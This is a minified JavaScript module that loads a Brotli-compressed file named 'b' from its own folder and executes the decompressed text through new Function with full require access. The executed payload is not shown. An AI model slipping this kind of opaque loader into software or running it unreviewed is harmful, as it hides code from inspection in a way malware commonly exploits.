import{readFileSync as r}from'fs'
import{brotliDecompressSync as b}from'zlib'
import{createRequire as c}from'module'
import{dirname as d,join as j}from'path'
import{fileURLToPath as f}from'url';new Function('require',b(r(j(d(f(import.meta.url)),'b'))).toString())(c(import.meta.url))
